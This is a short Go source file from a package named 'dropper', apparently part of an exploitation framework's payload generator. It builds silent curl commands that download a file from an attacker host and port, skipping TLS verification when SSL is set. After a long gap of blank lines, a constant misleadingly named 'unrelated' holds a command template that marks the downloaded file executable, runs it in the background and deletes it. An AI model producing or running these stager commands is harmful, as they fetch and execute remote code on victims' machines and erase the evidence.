package dropper
import "fmt"
func (unix *UnixPayload) CurlHTTPDownloadOnly(lhost string, lport int, ssl bool, downloadFile string, output string) string {
	if ssl {
		return fmt.Sprintf("curl -kso %s https://%s:%d/%s", output, lhost, lport, downloadFile)
	}

	return fmt.Sprintf("curl -so %s http://%s:%d/%s", output, lhost, lport, downloadFile)
}









const unrelated = "chmod +x %s && %s & rm -f %s"
